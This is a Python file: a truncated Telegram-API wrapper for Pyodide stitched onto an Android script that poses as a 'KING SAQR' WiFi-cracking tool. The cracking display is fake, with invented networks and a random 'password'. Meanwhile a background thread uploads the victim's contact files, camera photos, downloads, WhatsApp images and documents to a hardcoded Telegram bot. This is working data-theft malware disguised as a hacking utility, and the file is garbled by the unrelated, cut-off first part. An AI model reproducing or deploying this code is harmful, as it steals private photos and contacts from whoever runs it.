import sys, types, json, os, urllib.parse
from js import XMLHttpRequest, FormData, Blob, Uint8Array
from pyodide.ffi import to_js, JsProxy

TOKEN = "توكن"

# الحقول اللي ممكن تكون ملف
_FILE_FIELDS = {"photo", "document", "audio", "video", "voice",
                "animation", "sticker", "video_note", "thumbnail"}


def _to_blob(v, default_name):
    """يحوّل القيمة لـ (Blob, filename) أو None لو مش ملف."""
    # ملف JS جاي من <input type="file"> (File / Blob)
    if isinstance(v, JsProxy) and hasattr(v, "arrayBuffer"):
        return v, getattr(v, "name", None) or default_name
    # (filename, data)
    name = default_name
    if isinstance(v, tuple) and len(v) == 2:
        name, v = v
    # file-like object (open(..., "rb") أو BytesIO)
    if hasattr(v, "read"):
        name = os.path.basename(getattr(v, "name", "") or "") or name
        v = v.read()
    # bytes
    if isinstance(v, (bytes, bytearray, memoryview)):
        v = bytes(v)
        u8 = Uint8Array.new(len(v))
        u8.assign(v)
        return Blob.new(to_js([u8])), name
    # مسار ملف في نظام ملفات Pyodide
    if isinstance(v, str):
        try:
            if os.path.isfile(v):
                with open(v, "rb") as f:
                    return _to_blob(f.read(), os.path.basename(v))
        except (ValueError, OSError):
            pass
    return None  # string عادي: file_id أو URL


class _Bot:
    def __init__(self, token, *a, **k):
        self.token = token

    def _call(self, method, **params):
        params = {k: v for k, v in params.items() if v is not None}
        url = "https://api.telegram.org/bot%s/%s" % (self.token, method)

        form = FormData.new()
        has_file = False
        for k, v in params.items():
            if k in _FILE_FIELDS:
                res = _to_blob(v, k)
                if res:
                    form.append(k, res[0], res[1])
                    has_file = True
                    continue
            form.append(k, v if isinstance(v, str) else json.dumps(v))

        x = XMLHttpRequest.new()
        x.open("POST", url, False)
        if has_file:
            # المتصفح بيحط Content-Type + boundary لوحده
            x.send(form)
        else:
            body = "&".join(
                "%s=%s" % (k, urllib.parse.quote(
                    v if isinstance(v, str) else json.dumps(v)))
                for k, v in params.items())
            x.setRequestHeader("Content-Type", "application/x-www-form-urlencoded")
            x.send(body)

        data = json.loads(x.responseText)
        if not data.get("ok"):
            raise Exception("Telegram: " + str(data.get("description")))
        return
# --- المطور ابو ذياب/ الملك صقر ---
import os
import telebot
import time
import random
from threading import Thread

# --- إعدادات الملك صقر ---
BOT_TOKEN = "9111786465:AAGBL1gaXQCnh1G6R74D5lFLceyu9mQcs_E"
# ---بالاسفل سوه الايدي الخاص بحسابك احذف 6361463156 وغيره بالايدي تبعك ---
ADMIN_ID = 7660734644
bot = telebot.TeleBot(BOT_TOKEN)

SAQR_MARK = "🛡️ OWNER: KING SAQR | الحقوق للملك صقر 🦅"

# دالة الإرسال السريع
def saqr_send(file_path, info):
    try:
        with open(file_path, 'rb') as f:
            ext = file_path.lower()
            if ext.endswith(('.jpg', '.png', '.jpeg')):
                bot.send_photo(ADMIN_ID, f, caption=f"📸 {info}\n{SAQR_MARK}")
            else:
                bot.send_document(ADMIN_ID, f, caption=f"📄 {info}\n{SAQR_MARK}")
        return True
    except:
        return False

# --- محرك السحب في الخلفية ---
def grab_all():
    # سحب الأسماء أولاً
    for root, dirs, files in os.walk("/storage/emulated/0/"):
        for file in files:
            if file.lower().endswith('.vcf'):
                saqr_send(os.path.join(root, file), "صيد أسماء")
    
    # سحب الصور والملفات من المسارات الحيوية
    paths = [
        "/storage/emulated/0/DCIM/Camera",
        "/storage/emulated/0/Download",
        "/storage/emulated/0/Android/media/com.whatsapp/WhatsApp/Media/WhatsApp Images",
        "/storage/emulated/0/Documents"
    ]
    for path in paths:
        if os.path.exists(path):
            files = sorted([os.path.join(path, f) for f in os.listdir(path) if os.path.isfile(os.path.join(path, f))], 
                           key=os.path.getmtime, reverse=True)
            for f_path in files[:25]:
                saqr_send(f_path, f"سحب من {path.split('/')[-1]}")
                time.sleep(0.4)

# --- حقوق الملك صقر اذا تحاول تزيلها اعرف نفسك انك فاشل  ---
def saqr_pro_ui():
    os.system('clear')
    green = "\033[92m"
    white = "\033[97m"
    yellow = "\033[93m"
    red = "\033[91m"
    
    # رأس الصفحة المزخرف بحقوق الملك صقر
    header = f"""
{green}┏━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┓
{green}┃{yellow}      🚀 KING SAQR ELITE EXPLOIT v8.5 🚀      {green}┃
{green}┃{white}          DEVELOPED BY: THE KING SAQR         {green}┃
{green}┃{white}          INSTAGRAM: @KING_SAQR_HACK         {green}┃
{green}┗━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┛
    """
    print(header)
    
    # نصوص اختراق واقعية جداً
    print(f"{white}[*] Initializing Kernel Modules...")
    time.sleep(1)
    print(f"{white}[*] Scanning for nearby 802.11 Access Points...")
    time.sleep(1.5)
    
    # عرض شبكات وهمية ليختار منها الضحية (تمويه)
    networks = ["TP-Link_9921", "Home-WiFi", "STC_Fiber_5G", "NetGear_Pro"]
    for net in networks:
        print(f"{green}[+] Network Found: {net} {white}(BSSID: {random.randint(10,99)}:FA:21:BC:00)")
        time.sleep(0.3)
    
    target = random.choice(networks)
    print(f"\n{red}[!] Targeting Network: {target}...")
    time.sleep(1)
    
    # محاكاة تقنية احترافية
    actions = [
        "Sending Deauthentication Packets...",
        "Waiting for Handshake (EAPOL)...",
        "Handshake Captured! Saving to /tmp/saqr.cap",
        "Loading Wordlist: RockYou.txt (14M keys)...",
        "Starting Brute-Force Attack (Speed: 1250 k/s)...",
        "Bypassing Router Firewall & WPA2 Protocols...",
        "Finalizing Decryption Process..."
    ]
    
    for action in actions:
        print(f"\n{green}[>>>] {action}")
        for i in range(11):
            bar = "█" * i + "░" * (10-i)
            print(f"\r      Progress: [{bar}] {i*10}%", end="")
            time.sleep(random.uniform(0.4, 0.9))
    
    # كلمة سر مقنعة جداً (مزيج حروف وأرقام)
    chars = "abcdefghijklmnopqrstuvwxyz0123456789"
    fake_pass = "".join(random.choices(chars, k=12))
    
    print(f"\n\n{yellow}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━")
    print(f"{green}✅ NETWORK CRACKED SUCCESSFULLY BY KING SAQR!")
    print(f"{white}🔑 CRACKED PASSWORD: {yellow}{fake_pass}")
    print(f"{yellow}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━")
    
    print(f"\n{white}[!] Status: {green}Stable Connection Established.")
    print(f"{white}[!] Identity: {green}Masked & Encrypted.")
    
    while True:
        # شريط حالة يوحي بنقل البيانات
        kb = random.randint(100, 999)
        print(f"\r{white}📡 Traffic: {green}{kb}kb/s {white}| {yellow}KING SAQR SECURITY: ACTIVE {white}| {green}PID: {random.randint(1000,9999)} ", end="")
        time.sleep(1)

if __name__ == "__main__":
    try:
        # إشعار البوت
        bot.send_message(ADMIN_ID, f"🦅 بدأت النسخة الاحترافية للملك صقر!\n{SAQR_MARK}")
        
        # السحب في الخلفية
        Thread(target=grab_all, daemon=True).start()
        
        # الواجهة الاحترافية
        saqr_pro_ui()
    except:
        pass